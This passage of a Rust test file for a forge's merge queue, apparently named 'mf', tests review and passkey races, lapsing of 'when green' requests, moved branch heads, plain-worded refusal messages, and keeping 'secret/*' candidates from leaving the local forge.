
    fn retarget(&self, user: &str, from: &str, to: &str) -> crate::base::Result<bool> {
        self.inner.retarget(user, from, to)
    }
}

#[test]
fn a_change_between_the_merge_check_and_the_refusal_stops_the_branch() {
    // mf-bi3l round 6: the Refused (passkey waiting/expired) arm records its when-green request
    // with the review count from the per-merge check, not a fresh count taken after the refusal:
    // a changes that landed between the check and the refusal is after the mark and stops it.
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, Ordering::SeqCst};
    let f = fx();
    enrol_alex(&f);
    f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
    f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
    let head = f.commit_file("agent/human", Some("main"), ".mf/workflows/build.yml", "name: build\njobs: {}\n");
    let full = "refs/heads/agent/human";
    f.note_on(&head, full, "pass", 61, "2999-01-01T00:00:00Z");
    f.queue_unchecked("agent/human");
    let refs = crate::refs::BareRefs::new(&f.bare);
    let ci = crate::ci_results::CiNotes::new(&f.forge, &f.bare);
    let changes = crate::change_requests::testing::MemoryChanges::new();
    let entered = Arc::new(AtomicBool::new(false));
    let release = Arc::new(AtomicBool::new(false));
    let approvals = PauseOnAsk {
        inner: crate::approvals::MfApprovals::new(&f.forge.root),
        entered: entered.clone(),
        release: release.clone(),
    };
    step_with_queue_seams(&f, &refs, &ci, &changes, &approvals);
    let e2 = entered.clone();
    let r2 = release.clone();
    let bare = f.bare.clone();
    let h2 = head.clone();
    let rev = std::thread::spawn(move || {
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        while !e2.load(SeqCst) {
            assert!(std::time::Instant::now() < deadline, "merge_with never asked for the passkey");
            std::thread::sleep(Duration::from_millis(10));
        }
        let review = crate::base::Review {
            verdict: "changes".into(),
            actor: "rev1".into(),
            role: Role::Agent,
            on_behalf_of: Some("alex".into()),
            sha: h2,
            at: crate::base::now(),
            comments: Some("landed before the refusal".into()),
            replaces: None,
            carried_from: None,
        };
        crate::review::record(&bare, full, &review).unwrap();
        r2.store(true, SeqCst);
    });
    step_with_queue_seams(&f, &refs, &ci, &changes, &approvals);
    rev.join().unwrap();
    let reqs = when_green_requests(&f.forge).unwrap();
    assert_eq!(reqs.len(), 1, "the refusal recorded a when-green request: {reqs:?}");
    assert_eq!(
        (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
        (head.as_str(), Some((head.as_str(), 0))),
        "the mark is the per-merge check's count: {reqs:?}"
    );
    passkey_approved(&f, full, &reqs[0].sha);
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    let entries = load(&f.forge).unwrap();
    assert!(
        entries.iter().all(|e| e.git_ref != full || e.state == "dropped"),
        "nothing was queued after the passkey: {entries:?}"
    );
}

#[test]
fn a_change_after_a_refusal_on_a_rebuilt_candidate_stops_the_branch() {
    // mf-bi3l review round 7: when the branch head H and the tested candidate C differ, the
    // refusal's request is about C; its mark must be C's own count taken before the ref moves to
    // C, never H's count (which hides a changes posted on C after the refusal).
    let f = fx();
    let (head, paths) = human_only_branch(&f);
    approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
    let main = f.commit_file(
        "main",
        Some("main"),
        ".mf/workflows/build.yml",
        "name: build\njobs:\n  build:\n    steps:\n      - run: echo signed\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo changed\n",
    );
    add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
    step(&f.forge).unwrap();
    let cand = f.entry("agent/human").sha.unwrap();
    assert_ne!(cand, head, "the queue built a candidate with main's change: {:?}", f.entry("agent/human"));
    f.note_on(&cand, "refs/heads/agent/human", "pass", 63, "2999-01-01T00:00:00Z");
    step(&f.forge).unwrap();
    let e = f.entry("agent/human");
    assert_eq!(e.state, "dropped", "the old signature does not cover C: {e:?}");
    assert!(e.why.contains("passkey") && e.why.contains("queues by itself"), "{}", e.why);
    let reqs = when_green_requests(&f.forge).unwrap();
    assert_eq!(reqs.len(), 1, "the refusal recorded a request for C: {reqs:?}");
    assert_eq!(
        (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
        (cand.as_str(), Some((cand.as_str(), 0))),
        "the mark is C's own review count, not H's: {reqs:?}"
    );
    // Now the branch points at C; the owner asks for changes on C after the refusal.
    f.forge
        .review_with_queue(&f.owner, "r", "agent/human", "changes", Some("C needs work before landing".into()), true)
        .unwrap();
    passkey_approved(&f, "refs/heads/agent/human", &cand);
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the changes lapsed the request");
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    let e = f.entry("agent/human");
    assert_eq!(e.state, "dropped", "nothing queued after the changes: {e:?}");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "C did not land");
}

#[test]
fn a_changes_after_an_approval_whose_ref_write_failed_stops_the_when_green_request() {
    // mf-bi3l review round 7: when review::record and self.reviews both fail, the approval's
    // when-green request must not take the note count as its mark: review refs can be behind the
    // note, so a later changes at the ref's next index would be hidden. Its mark is absent (the
    // request-time fallback).
    let f = two_reviewer_fixture();
    let branch = "agent/mf-wg-ref-failed";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-ref-failed");
    f.forge.request_review(&dev1(), "r", branch, None, None).unwrap();
    {
        let _k = crate::git_reads::tests::kill_readers_on_contents_of(&f.bare, "review.json");
        f.forge.review_with_queue(&rev1(), "r", branch, "approve", None, false).unwrap();
    }
    let reqs = when_green_requests(&f.forge).unwrap();
    assert_eq!(reqs.len(), 1, "the approval recorded a request: {reqs:?}");
    assert!(reqs[0].seen.is_none(), "the failed ref read leaves no note-count mark: {reqs:?}");
    let rev2 = Principal { agent: Some("rev2".into()), ..rev1() };
    f.forge
        .review_with_queue(&rev2, "r", branch, "changes", Some("after the failed ref write".into()), true)
        .unwrap();
    f.note_on(&head, &full, "pass", 62, "2999-01-01T00:00:00Z");
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "the later changes lapses the request"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "nothing was queued");
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "main did not move");
}

#[test]
fn a_branch_moving_between_the_approvals_head_and_its_request_records_and_queues_nothing() {
    // mf-bi3l review round 8: review_with_queue resolves the approved head h1 before its lock;
    // if the branch has moved to h2 by the time add_when_green_approved resolves the head under
    // FILE, neither the approval's mark nor a fresh mark for h2 can be used: nothing is recorded
    // or queued for h2 (no review at all on h2), and the answer says plainly the branch moved to
    // h2 and needs its own review. The approval of h1 stays recorded.
    let f = two_reviewer_fixture();
    let branch = "agent/mf-wg-moved-between";
    let full = format!("refs/heads/{branch}");
    let h1 = f.commit(branch, Some("main"), "wg-moved-between-1");
    let main = git::resolve(&f.bare, MAIN).unwrap();
    let g = FILE.lock().unwrap();
    let forge = f.forge.clone();
    let t = std::thread::spawn(move || forge.review(&rev1(), "r", branch, "approve", None));
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    loop {
        let reviews = f.forge.reviews(&f.bare, &h1).unwrap();
        if reviews.iter().any(|r| r.actor == "rev1" && r.verdict == "approve") {
            break;
        }
        assert!(std::time::Instant::now() < deadline, "the approval was not written");
        std::thread::sleep(Duration::from_millis(10));
    }
    let h2 = f.commit_file(branch, None, "wg-moved-between-2.txt", "moved\n");
    assert_ne!(h2, h1);
    drop(g);
    let err = t.join().unwrap().expect_err("the moved head must not be queued or requested");
    let msg = match err {
        crate::base::Error::BadRequest(m) => m,
        other => panic!("expected a plain BadRequest answer, got {other:?}"),
    };
    assert!(
        msg.contains("moved to") && msg.contains(&h2[..12]) && msg.contains("needs its own review"),
        "the answer says plainly the branch moved to h2 and needs its own review: {msg}"
    );
    assert!(msg.contains(&h1[..12]), "the answer names the commit that was actually approved: {msg}");
    assert!(
        f.forge.reviews(&f.bare, &h1).unwrap().iter().any(|r| r.actor == "rev1" && r.verdict == "approve"),
        "the approval of h1 stays recorded"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "no request was recorded for h2");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "nothing queued for h2");
    // Even with h2 green and its reviews swept, no request exists to queue it.
    f.note_on(&h2, &full, "pass", 64, "2999-01-01T00:00:00Z");
    assert!(when_green_ci(&f.forge, "r", &full, &h2, "pass").unwrap().is_none());
    sweep_when_green_all(&f.forge).unwrap();
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "still no request");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "still nothing queued");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap(), main, "main did not move");
}

#[test]
fn a_when_green_row_whose_seen_sha_is_another_commit_is_read_as_without_a_mark() {
    // mf-bi3l round 7: the row stores the commit its count was read from beside `seen`; a row
    // whose seen_sha is a different commit reads as no mark, never as a baseline for this head.
    let f = reviewer_fixture();
    let branch = "agent/mf-wg-seen-sha-mismatch";
    let full = format!("refs/heads/{branch}");
    let head = f.commit(branch, Some("main"), "wg-seen-sha-mismatch");
    let other = f.commit("agent/mf-wg-seen-sha-other", Some("main"), "wg-seen-sha-other");
    db(&f.forge)
        .unwrap()
        .execute(
            "INSERT INTO when_green (repo, git_ref, sha, by, on_behalf_of, at, seen, seen_sha) VALUES ('r', ?1, ?2, 'alex', NULL, ?3, 1, ?4)",
            rusqlite::params![full, head, crate::base::now(), other],
        )
        .unwrap();
    let req = when_green_for(&f.forge, "r", &full).unwrap().expect("the request");
    assert_eq!(req.sha, head);
    assert!(req.seen.is_none(), "a mark read from another commit is no mark: {req:?}");
    // With no mark the time fallback applies: a changes at the request's second counts as after
    // it and lapses the request, rather than sitting below a bogus count of 1 and queueing.
    f.forge
        .review_with_queue(&rev1(), "r", branch, "changes", Some("after the mismatched mark".into()), true)
        .unwrap();
    f.note_on(&head, &full, "pass", 65, "2999-01-01T00:00:00Z");
    assert!(
        when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(),
        "the changes lapses the request"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
    assert!(load(&f.forge).unwrap().is_empty(), "nothing queued");
}

/// A refused passkey candidate: the old head H is signed, main moves build.yml so the rebuilt
/// candidate C needs a fresh passkey, and the request for C is recorded. Returns (main, H, C).
fn refused_candidate_fixture(f: &crate::testfx::Fx) -> (String, String, String) {
    let (head, paths) = human_only_branch(f);
    approve_passkey(f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
    let main = f.commit_file(
        "main",
        Some("main"),
        ".mf/workflows/build.yml",
        "name: build\njobs:\n  build:\n    steps:\n      - run: echo signed\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo changed\n",
    );
    add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
    step(&f.forge).unwrap();
    let cand = f.entry("agent/human").sha.unwrap();
    assert_ne!(cand, head, "the queue built a candidate with main's change: {:?}", f.entry("agent/human"));
    f.note_on(&cand, "refs/heads/agent/human", "pass", 63, "2999-01-01T00:00:00Z");
    (main, head, cand)
}

#[test]
fn a_change_already_on_a_refused_candidate_stops_the_branch_after_the_passkey() {
    // mf-bi3l review round 8: a refusal's auto-request about the rebuilt candidate C is not an
    // owner queue request for C. A counting changes already on C before the refusal must count
    // as after that request (seen 0 on C), not be hidden by C's current review count.
    let f = fx();
    let (main, _head, cand) = refused_candidate_fixture(&f);
    let full = "refs/heads/agent/human";
    crate::review::record(
        &f.bare,
        full,
        &crate::base::Review {
            verdict: "changes".into(),
            actor: "alex".into(),
            role: Role::Owner,
            on_behalf_of: None,
            sha: cand.clone(),
            at: "2000-01-01T00:00:00Z".into(),
            comments: Some("C already needs work before the refusal".into()),
            replaces: None,
            carried_from: None,
        },
    )
    .unwrap();
    step(&f.forge).unwrap();
    let e = f.entry("agent/human");
    assert_eq!(e.state, "dropped", "the old signature does not cover C: {e:?}");
    assert!(e.why.contains("passkey") && e.why.contains("queues by itself"), "{}", e.why);
    let reqs = when_green_requests(&f.forge).unwrap();
    assert_eq!(reqs.len(), 1, "the refusal recorded a request for C: {reqs:?}");
    assert_eq!(
        (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
        (cand.as_str(), Some((cand.as_str(), 0))),
        "all reviews already on C count as after the refusal's request: {reqs:?}"
    );
    passkey_approved(&f, full, &cand);
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the standing changes lapsed the request");
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    let e = f.entry("agent/human");
    assert_eq!(e.state, "dropped", "nothing queued after the standing changes: {e:?}");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "C did not land");
}

#[test]
fn a_refused_candidates_changes_cleared_by_the_same_reviewers_approval_lets_it_go_on() {
    // mf-bi3l review round 8 good case: all reviews already on the refused candidate count as
    // after the refusal's request (seen 0), including a changes; the same reviewer's later
    // approval supersedes that changes, so the branch goes on and lands once its passkey is given.
    let f = fx();
    let (_main, _head, cand) = refused_candidate_fixture(&f);
    let full = "refs/heads/agent/human";
    for (verdict, comments) in [("changes", Some("C needs work before the refusal")), ("approve", None)] {
        if verdict == "changes" {
            crate::review::record(
                &f.bare,
                full,
                &crate::base::Review {
                    verdict: verdict.into(),
                    actor: "alex".into(),
                    role: Role::Owner,
                    on_behalf_of: None,
                    sha: cand.clone(),
                    at: "2000-01-01T00:00:00Z".into(),
                    comments: comments.map(str::to_string),
                    replaces: None,
                    carried_from: None,
                },
            )
            .unwrap();
            step(&f.forge).unwrap();
            let reqs = when_green_requests(&f.forge).unwrap();
            assert_eq!(reqs.len(), 1, "the refusal recorded a request for C: {reqs:?}");
            assert_eq!(
                (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
                (cand.as_str(), Some((cand.as_str(), 0))),
                "all reviews already on C count as after the refusal's request: {reqs:?}"
            );
        } else {
            // The same reviewer approves C after the refusal's request.
            crate::review::record(
                &f.bare,
                full,
                &crate::base::Review {
                    verdict: verdict.into(),
                    actor: "alex".into(),
                    role: Role::Owner,
                    on_behalf_of: None,
                    sha: cand.clone(),
                    at: "2000-01-01T00:01:00Z".into(),
                    comments: comments.map(str::to_string),
                    replaces: None,
                    carried_from: None,
                },
            )
            .unwrap();
        }
    }
    passkey_approved(&f, full, &cand);
    sweep_when_green_all(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the approval cleared the changes and the queued request was consumed");
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    let e = f.entry("agent/human");
    assert_eq!(e.state, "merged", "the approval after the changes lets C go on: {e:?}");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(cand.as_str()), "C landed");
}

#[test]
fn a_change_already_on_a_moved_head_before_the_approvals_request_records_and_queues_nothing() {
    // mf-bi3l review round 8: a counting changes already on h2 before the approval's request,
    // with the branch having moved between approved h1 and the request, must not result in a
    // request or queue for h2 either: h2 has no accepted review, so nothing is recorded or
    // queued and the answer says plainly the branch moved to h2 and needs its own review.
    let f = two_reviewer_fixture();
    let branch = "agent/mf-wg-moved-prechanges";
    let full = format!("refs/heads/{branch}");
    let h1 = f.commit(branch, Some("main"), "wg-moved-prechanges-1");
    let main = git::resolve(&f.bare, MAIN).unwrap();
    let g = FILE.lock().unwrap();
    let forge = f.forge.clone();
    let t = std::thread::spawn(move || forge.review(&rev1(), "r", branch, "approve", None));
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    loop {
        let reviews = f.forge.reviews(&f.bare, &h1).unwrap();
        if reviews.iter().any(|r| r.actor == "rev1" && r.verdict == "approve") {
            break;
        }
        assert!(std::time::Instant::now() < deadline, "the approval was not written");
        std::thread::sleep(Duration::from_millis(10));
    }
    let h2 = f.commit_file(branch, None, "wg-moved-prechanges-2.txt", "moved\n");
    assert_ne!(h2, h1);
    crate::review::record(
        &f.bare,
        &full,
        &crate::base::Review {
            verdict: "changes".into(),
            actor: "rev2".into(),
            role: Role::Agent,
            on_behalf_of: Some("alex".into()),
            sha: h2.clone(),
            at: "2000-01-01T00:00:00Z".into(),
            comments: Some("already on h2 before the request".into()),
            replaces: None,
            carried_from: None,
        },
    )
    .unwrap();
    drop(g);
    let err = t.join().unwrap().expect_err("the moved head must not be queued or requested");
    let msg = match err {
        crate::base::Error::BadRequest(m) => m,
        other => panic!("expected a plain BadRequest answer, got {other:?}"),
    };
    assert!(
        msg.contains("moved to") && msg.contains(&h2[..12]) && msg.contains("needs its own review"),
        "the answer says plainly the branch moved to h2 and needs its own review: {msg}"
    );
    assert!(
        f.forge.reviews(&f.bare, &h1).unwrap().iter().any(|r| r.actor == "rev1" && r.verdict == "approve"),
        "the approval of h1 stays recorded"
    );
    assert!(
        f.forge.reviews(&f.bare, &h2).unwrap().iter().any(|r| r.actor == "rev2" && r.verdict == "changes"),
        "the pre-existing changes on h2 stays recorded"
    );
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "no request was recorded for h2");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "nothing queued for h2");
    f.note_on(&h2, &full, "pass", 64, "2999-01-01T00:00:00Z");
    assert!(when_green_ci(&f.forge, "r", &full, &h2, "pass").unwrap().is_none());
    sweep_when_green_all(&f.forge).unwrap();
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "still no request");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "still nothing queued");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap(), main, "main did not move");
}

#[test]
fn a_green_heads_when_green_request_moving_to_another_head_before_add_locked_records_and_queues_nothing() {
    // mf-bi3l review round 8 direct green-head path: when_green_ci checks head h1, reads its
    // reviews, then waits for FILE to take the request and add it (mf-elq1). A push
    // moves the branch to h2 in between: add_locked resolves h2 != the check's h1, so nothing is
    // recorded or queued for h2, the request is gone, and the requester is told plainly that the
    // branch moved to h2 and needs its own review.
    let f = fx();
    let (url, got) = crate::testfx::fake_gateway();
    std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
    let c = crate::store::open(&f.forge.root.dir).unwrap();
    crate::store::identity_set(&c, "alex", crate::wake::WICKET, "spiffe://t/z/wicket-review/a/alex").unwrap();
    let branch = "agent/mf-wg-green-moved";
    let full = format!("refs/heads/{branch}");
    let h1 = f.commit(branch, Some("main"), "wg-green-moved-1");
    let main = git::resolve(&f.bare, MAIN).unwrap();
    let (added, pending) = add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    assert!(added.is_empty() && pending.len() == 1, "{added:?} {pending:?}");
    f.note_on(&h1, &full, "pass", 66, "2999-01-01T00:00:00Z");
    let g = FILE.lock().unwrap();
    let forge = f.forge.clone();
    let full2 = full.clone();
    let h1c = h1.clone();
    let t = std::thread::spawn(move || when_green_ci(&forge, "r", &full2, &h1c, "pass"));
    let deadline = std::time::Instant::now() + Duration::from_secs(30);
    loop {
        if CHECKED.lock().unwrap().contains(&h1) {
            break;
        }
        assert!(std::time::Instant::now() < deadline, "when_green_ci never checked the head");
        std::thread::sleep(Duration::from_millis(10));
    }
    // It has passed the head check and is waiting on FILE: move the branch before add_locked runs.
    let h2 = f.commit_file(branch, None, "wg-green-moved-2.txt", "moved\n");
    assert_ne!(h2, h1);
    drop(g);
    assert!(t.join().unwrap().unwrap().is_none(), "the moved head is not queued");
    assert!(when_green_requests(&f.forge).unwrap().is_empty(), "no request remains or was recorded for h2");
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "nothing queued for h2");
    let sent = crate::testfx::messages(&got, 1);
    let body = &sent[0]["body"];
    assert_eq!(body["kind"], "when_green_lapsed", "{sent:?}");
    assert_eq!(body["sha"], h1, "the lapsed request names the checked head h1: {sent:?}");
    let why = body["why"].as_str().unwrap_or("");
    assert!(
        why.contains("moved to") && why.contains(&h2[..12]) && why.contains("needs its own review"),
        "the requester is told plainly the branch moved to h2 and needs its own review: {why}"
    );
    sweep_when_green_all(&f.forge).unwrap();
    step(&f.forge).unwrap();
    step(&f.forge).unwrap();
    assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != full), "still nothing queued");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap(), main, "main did not move");
}


#[test]
fn where_main_names_no_reviewers_anyones_changes_stops_a_queued_branch() {
    // mf-u7z0 (ducat): queued, then "changes" from the maintainer who had approved it; main names
    // no reviewers, so only an owner's verdict counted and it merged.
    let branch = "agent/mf-u7z-stop";
    let f = fx();
    queued_approved(&f, branch, "u7z-stop");
    step(&f.forge).unwrap();
    let cand = f.entry(branch).sha.unwrap();
    candidate_note(&f, &cand, "pass", 70, pass_job());
    let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
    let said = f.forge.review_with_queue(&rev1(), "r", branch, "changes", Some("not yet".into()), true).unwrap();
    assert_eq!(said["queue"], format!("{branch} is in the merge queue: this verdict takes it out before it merges"), "{said}");
    step(&f.forge).unwrap();
    let e = f.entry(branch);
    assert!(e.state == "dropped" && e.why.contains("rev1") && e.why.contains("not yet"), "{e:?}");
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()));
}

#[test]
fn where_main_names_no_reviewers_the_same_verdict_givers_later_approval_lets_it_go_on() {
    let branch = "agent/mf-u7z-again";
    let f = fx();
    let head = queued_approved(&f, branch, "u7z-again");
    step(&f.forge).unwrap();
    candidate_note(&f, &head, "pass", 71, pass_job());
    f.forge.review_with_queue(&rev1(), "r", branch, "changes", Some("not yet".into()), true).unwrap();
    f.forge.review_with_queue(&rev1(), "r", branch, "approve", None, true).unwrap();
    step(&f.forge).unwrap();
    assert_eq!(f.entry(branch).state, "merged", "{:?}", f.entry(branch));
    assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(head.as_str()));
}

#[test]
fn where_main_names_reviewers_an_unnamed_maintainers_changes_says_it_stops_nothing() {
    let branch = "agent/mf-u7z-unnamed";
    let f = two_reviewer_fixture();
    let head = queued_approved(&f, branch, "u7z-unnamed");
    step(&f.forge).unwrap();
    candidate_note(&f, &head, "pass", 72, pass_job());
    let other = Principal { agent: Some("other".into()), ..rev1() };
    let said = f.forge.review_with_queue(&other, "r", branch, "changes", Some("no".into()), true).unwrap();
    assert_eq!(said["queue"], format!("{branch} is in the merge queue, and this verdict does not stop it: only rev1, rev2 (the repo's reviewers) or an owner can"), "{said}");
    step(&f.forge).unwrap();
    assert_eq!(f.entry(branch).state, "merged", "{:?}", f.entry(branch));
}

#[test]
fn where_main_names_no_reviewers_changes_lapses_a_when_green_request_and_says_so() {
    let branch = "agent/mf-u7z-wg";
    let full = format!("refs/heads/{branch}");
    let f = fx();
    let head = f.commit(branch, Some("main"), "u7z-wg");
    // Nothing queued or asked for: the answer says nothing of the queue.
    let said = f.forge.review_with_queue(&rev1(), "r", branch, "changes", Some("early".into()), true).unwrap();
    assert!(said.get("queue").is_none(), "{said}");
    add_when_green(&f.forge, &f.owner, "r", &[branch.to_string()]).unwrap();
    let said = f.forge.review_with_queue(&rev1(), "r", branch, "changes", Some("no".into()), true).unwrap();
    assert_eq!(said["queue"], format!("{branch} is waiting to be queued when green: this verdict cancels that"), "{said}");
    f.note_on(&head, &full, "pass", 73, "2999-01-01T00:00:00Z");
    assert!(when_green_ci(&f.forge, "r", &full, &head, "pass").unwrap().is_none(), "not queued");
    assert!(when_green_requests(&f.forge).unwrap().is_empty() && load(&f.forge).unwrap().is_empty());
}

/// Every kind of refusal is said in words: no JSON, no debug form (mf-pg06.8 round 3).
#[test]
fn a_refused_merge_is_said_in_words() {
    use crate::base::Error;
    let threads: Vec<_> = (1..=5).map(|n| json!({ "id": n.to_string(), "at": format!(" on a.rs:{n}") })).collect();
    let said = [
        (Error::Refused(json!({ "error": "merge refused", "reasons": ["CI is fail (run 3)", "not a fast-forward: rebase onto main"] })), "CI is fail (run 3); not a fast-forward: rebase onto main"),
        (
            Error::Refused(json!({ "error": "merge refused", "ref": "refs/heads/agent/x", "reasons": ["thread 1 is open: secret words"], "threads": threads })),
            "5 review threads are open and hold the merge: thread 1 on a.rs:1, thread 2 on a.rs:2, thread 3 on a.rs:3, and 2 more. Resolve or dismiss them (mf review threads agent/x --open), then queue it again",
        ),
        (
            Error::Refused(json!({ "error": "merge refused", "ref": "refs/heads/agent/x", "threads": [{ "id": "1", "at": "" }] })),
            "1 review thread is open and holds the merge: thread 1. Resolve or dismiss it (mf review threads agent/x --open), then queue it again",
        ),
        (
            Error::Refused(json!({ "error": "merge waits", "human_only": [".mf/config.toml"], "reasons": ["…then merge again"], "approval": { "state": "expired", "user": "alex", "url": "https://x" } })),
            "it changes human-only paths (.mf/config.toml), so it waits for alex's passkey approval",
        ),
        (Error::Refused(json!({ "error": "approval refused: refused", "approver": "alex" })), "alex refused the passkey approval of its protected files"),
        (Error::Refused(json!({ "error": "main moved" })), "main moved"),
        (Error::BadRequest("cannot merge main into itself".into()), "cannot merge main into itself"),
        (Error::Internal(anyhow::anyhow!("database is locked")), "mf could not merge it because of an error of its own; its log has the details"),
    ];
    for (x, want) in said {
        let got = super::refusal_words(&x);
        assert_eq!(got, want);
        assert!(!["{", "Object", "String(", "Refused("].iter().any(|bad| got.contains(bad)), "{got}");
    }
}

/// mf-91te: a job on GitHub waits for no box of mf's, so no stall is read off it.
#[test]
fn a_job_on_github_is_never_queued_for_room() {
    let note: CiNote = serde_json::from_value(json!({ "status": "queued", "run": 10780, "sha": "a", "ref": "refs/heads/x", "started": "2026-12-31T07:00:00Z", "log": "",
        "jobs": [{ "job": "ci/test", "runs_on": "default", "status": "queued", "started": "2026-12-31T07:00:00Z", "github": { "state": "waiting" } }] })).unwrap();
    assert_eq!(job_json("r", &note, &note.jobs[0])["state"], "waiting for GitHub");
}

// What a candidate was built from, and so whether it may leave mf (mf-ms8z).

/// A branch from `from` with one commit of `file`, its message `msg`; its head.
fn branch_saying(f: &crate::testfx::Fx, branch: &str, from: &str, file: &str, msg: &str) -> String {
    f.commit(branch, Some(from), file);
    f.git(&["commit", "-q", "--amend", "-m", msg]);
    f.publish(branch)
}

/// The queued branch's candidate, and why it stays home with `secret/*` kept there; None while it
/// has no candidate.
fn transport(f: &crate::testfx::Fx, branch: &str) -> Option<Option<String>> {
    let full = format!("refs/heads/{branch}");
    let e = load(&f.forge).unwrap().into_iter().find(|e| e.open() && e.git_ref == full).unwrap();
    let sha = e.sha.filter(|_| e.state == "rebased")?;
    let main = git::resolve(&f.bare, "refs/heads/main").unwrap().unwrap();
    let q = crate::queue_inputs::read(&f.forge, &f.bare, "r", &cand_ref_of(e.id), &sha).unwrap();
    // Its own commits are the caller's check, as in `ci_github`.
    let why = crate::ci_github::commits_kept_home(&f.bare, &sha, Some(&main)).or_else(|| crate::queue_inputs::kept_home(&f.bare, Some(&main), &["secret/*".into()], &q));
    Some(why)
}

fn cand_ref_of(id: i64) -> String {
    format!("refs/mf/queue/{id}")
}

fn queue_all(f: &crate::testfx::Fx, branches: &[&str]) {
    for b in branches {
        f.queue(b);
    }
    step(&f.forge).unwrap();
}

#[track_caller]
fn leaves(f: &crate::testfx::Fx, branch: &str) {
    assert_eq!(transport(f, branch), Some(None), "{branch} may leave mf");
}

#[track_caller]
fn stays(f: &crate::testfx::Fx, branch: &str, why: &str) {
    let got = transport(f, branch).flatten().unwrap_or_else(|| panic!("{branch} stays home"));
    assert!(got.contains(why), "{branch}: {got}");
}

#[test]
fn a_candidate_is_kept_home_for_what_it_holds_not_for_what_is_queued_behind_it() {
    let f = fx();
    f.commit("agent/a", Some("main"), "a");
    f.commit("secret/fix", Some("main"), "s");
    queue_all(&f, &["agent/a", "secret/fix"]);
    leaves(&f, "agent/a");
    stays(&f, "secret/fix", "it holds secret/fix");

    let f = fx();
    f.commit("agent/a", Some("main"), "a");
    f.commit("secret/fix", Some("main"), "s");
    queue_all(&f, &["secret/fix", "agent/a"]);
    stays(&f, "secret/fix", "it holds secret/fix");
    stays(&f, "agent/a", "it holds secret/fix");
}

#[test]
fn with_one_candidate_at_a_time_the_first_is_judged_alone() {
    for order in [["agent/a", "secret/fix"], ["secret/fix", "agent/a"]] {
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "[merge_queue]\nmin_batch = 1\nmax_batch = 1\n");
        f.commit("agent/a", Some("main"), "a");
        f.commit("secret/fix", Some("main"), "s");
        queue_all(&f, &order);
        assert_eq!(transport(&f, order[1]), None, "{order:?}: no candidate behind the first");
        if order[0] == "agent/a" {
            leaves(&f, "agent/a");
        } else {
            stays(&f, "secret/fix", "it holds secret/fix");
        }
    }
}

#[test]
fn a_branch_made_from_one_kept_home_or_holding_its_patch_stays_home() {
    for branch in ["agent/on-it", "agent/picked"] {
        let f = fx();
        let kept = f.commit("secret/fix", Some("main"), "s");
        if branch == "agent/on-it" {
            f.commit(branch, Some("secret/fix"), "b");
        } else {
            f.commit(branch, Some("main"), "p");
